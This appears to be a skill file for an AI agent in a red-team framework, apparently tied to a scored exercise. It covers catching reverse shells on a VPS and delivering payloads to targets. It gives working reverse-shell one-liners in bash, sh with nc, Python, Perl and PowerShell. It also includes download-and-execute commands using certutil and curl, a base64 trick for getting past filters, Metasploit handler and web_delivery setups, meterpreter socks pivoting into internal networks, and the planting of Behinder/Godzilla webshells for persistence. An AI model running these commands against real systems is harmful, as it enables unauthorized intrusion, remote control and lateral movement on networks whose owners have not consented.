---
name: shell-handler
description: Reverse shells and payload delivery: start MSF/nc/socat listeners on the VPS to catch shells, or have the target pull a payload down itself
whenToUse: When RCE/command execution needs to call back, follow-up payloads must be delivered, or a one-shot command execution must become an interactive session
role: exploit
enabled: true
---

# Reverse shells and payload delivery (obtaining a callback session)

> **Load the VPS config first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from local configuration,
> first written into `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it has never been configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

**Command execution ≠ a session**. A one-off `?cmd=whoami` only proves a vulnerability exists; it cannot sustain operations. This skill turns "able to execute commands"
into a **stable, interactive, reusable** callback session, and delivers follow-up payloads (shells, tunnels, scanners).

## Local infrastructure

| Item | Value |
| --- | --- |
| VPS | `$REDTEAM_VPS_HOST` (SSH port 22, private key `$DSH_HOME/redteam/toolkit/vps/id_rsa`) |
| Payload distribution | `http://$REDTEAM_VPS_HOST:9100/` (fscan/gogo/Behinder shell/Godzilla shell already synced) |
| Listener port range | `9000-9999` |
| Session management | `tmux` (listeners must run inside tmux, otherwise they are lost on disconnect) |
| Local tools | `nc`, `socat`, `msfconsole` 6.5.3 (`exploit/multi/handler`, `exploit/multi/script/web_delivery` confirmed present) |

Companion skills: `vps-reverse-shell` (concrete VPS login and listener operations), `webshell-toolkit` (dropping a Behinder/Godzilla shell).

## 1. Selection: when to use which

| Scenario | Approach |
| --- | --- |
| **Temporary verification** (just want to run one command and see output) | `nc -lvnp <port>` + a bash/python callback on the target; move on once it suffices |
| **Long-term operation / file transfer / opening tunnels** (**mainstay**) | **MSF `multi/handler`** (auto-reconnect, meterpreter upgrade, can open socks) |
| **The target can only egress over HTTP(S)** | `web_delivery` (MSF generates a one-liner; the target pulls the payload itself) |
| **Windows target, stability needed** | MSF handler + `shell_to_meterpreter` upgrade |
| **Intranet traffic must be proxied back** | After getting the shell, do **not** proxy through the shell — drop a WebShell → `suo5-tunnel` (see the skill) |

## 2. MSF handler (recommended mainstay)

```bash
# 1) Start the listener inside tmux on the VPS (either this machine or the VPS works; depends on the callback direction)
tmux new -s handler
msfconsole -q

msf6 > use exploit/multi/handler
msf6 > set payload linux/x64/meterpreter/reverse_tcp   # Windows: windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9001
msf6 > set ExitOnSession false      # key: do not exit when a session drops; keep waiting for reconnects
msf6 > exploit -j                    # listen in the background
```

**Confirm the port is free before listening**: `ss -lntp | grep 9001`; the VPS security group must allow that port.

A complete chain example of one-shot delivery + catching the session:
```bash
# Target side (assuming there is a command-execution point)
bash -c 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1'
# Use another one when bash is absent (see the table below)
```

## 3. One-line callbacks per language (choose by target environment)

```bash
# Linux - bash
bash -i >& /dev/tcp/<IP>/<PORT> 0>&1
# Linux - no bash (sh + nc)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP> <PORT> > /tmp/f
# Linux - python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",<PORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
# Linux - perl
perl -e 'use Socket;$i="<IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Windows - powershell (mind escaping and the execution policy)
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<IP>',<PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
# Windows - download a payload with certutil and execute it
certutil -urlcache -split -f http://$REDTEAM_VPS_HOST:9100/fscan.exe C:\Windows\Temp\f.exe && C:\Windows\Temp\f.exe -h 10.0.0.0/24
# Linux - download a payload with curl/wget
curl -s http://$REDTEAM_VPS_HOST:9100/gogo -o /tmp/gogo && chmod +x /tmp/gogo && /tmp/gogo -i 10.0.0.0/24 -m ss
```

**Encoding bypass**: when spaces/quotes in a command are blocked, base64-encode it and decode on the target:
```bash
# Generate (this machine)
echo -n 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1' | base64 -w0
# Execute on the target
echo <BASE64> | base64 -d | bash
```

## 4. MSF web_delivery (when only HTTP egress is possible)

```bash
msf6 > use exploit/multi/script/web_delivery
msf6 > set target 7              # 7 = Linux Python (run show targets first to see the list)
msf6 > set payload python/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9002
msf6 > exploit -j
# MSF prints a one-line command (of the form python -c "import urllib.request;...");
# deliver it to the target's command-execution point → the target pulls the payload itself → the session is established
```

## 5. Upgrade and maintenance

```bash
# Upgrade a shell to meterpreter (can open socks, transfer files, escalate privileges)
msf6 > sessions -l
msf6 > sessions -u <id>            # or use post/multi/manage/shell_to_meterpreter

# Open an intranet socks proxy through meterpreter
meterpreter > run autoroute -s 10.0.0.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > exploit -j
# Afterwards point proxychains at 127.0.0.1:1080 to enter the intranet
```
> ⚠️ Scoring rule: **a proxy running only on your own VPS does not count as a tunnel**. Intranet targets reached through a meterpreter autoroute count as
> `entry_kind=target-agent` (forwarded through a process already controlled on the target); when registering with `redteam_tunnel_add` you must clearly state the target-side end.

## 6. Discipline (must be observed)

1. **Listeners must run inside tmux**: an SSH disconnect kills the listener and the session is lost. `tmux new -s handler` / `tmux a -t handler`.
2. **Probe port occupancy first** and allow it in the VPS security group; do not open too many listeners on one machine at once (use the 9000-9999 range in order).
3. **A reverse shell is "the target connecting outward on its own initiative"**: when target egress is restricted, first try HTTP(S) egress (80/443/8080);
   if there is no egress at all, you can only go through a WebShell + tunnel (`suo5-tunnel`).
4. **Do not run payloads that restart services on production systems**; for privilege escalation/kernel-exploit style operations, assess the restart risk first.
5. **Sessions must be registered**: right after obtaining a shell, use `redteam_session_check` so it is usable later; see `redteam_tunnel_add` for tunnel registration.

## 7. Output and persistence (mandatory)

1. **Score immediately on obtaining a callback session**: `redteam_score_hit` (`server-host` / `server-host`), with `evidence` as "资产｜shell 类型与权限" = "asset | shell type and privileges" (e.g. `10.0.0.5｜root shell（uid=0）`).
2. **Persist the session**: `redteam_access_add` (`method=reverse-shell`, stating `target`, `user`, `privilege`, listener address and port).
3. **Persist the tunnel** (if the intranet was reached through it): `redteam_tunnel_add`, where `entry_kind` must clearly state the target-side end
   (`target-outbound`=target callback, or an frp client running on the target; `target-http`=suo5 through the target WebShell; `target-agent`=forwarded through a process already controlled on the target),
   then actually test connectivity with `redteam_session_check`.
4. `redteam_chain_add` for each key action: `stage_code=internet` (obtaining privileges on the internet side) / `boundary` (building a tunnel) / `internal`,
   with `tool` holding the **actual command text** (including the full reverse command or MSF configuration) and `result` the output summary (e.g. `uid=0(root) gid=0(root)`).
5. **Deliver an entry point the user can reuse**: prefer dropping a **Behinder/Godzilla shell** (skill `webshell-toolkit`) — the user can connect and operate directly from the console;
   for a temporary reverse session, state that "this is a one-shot session, not a delivery entry point".
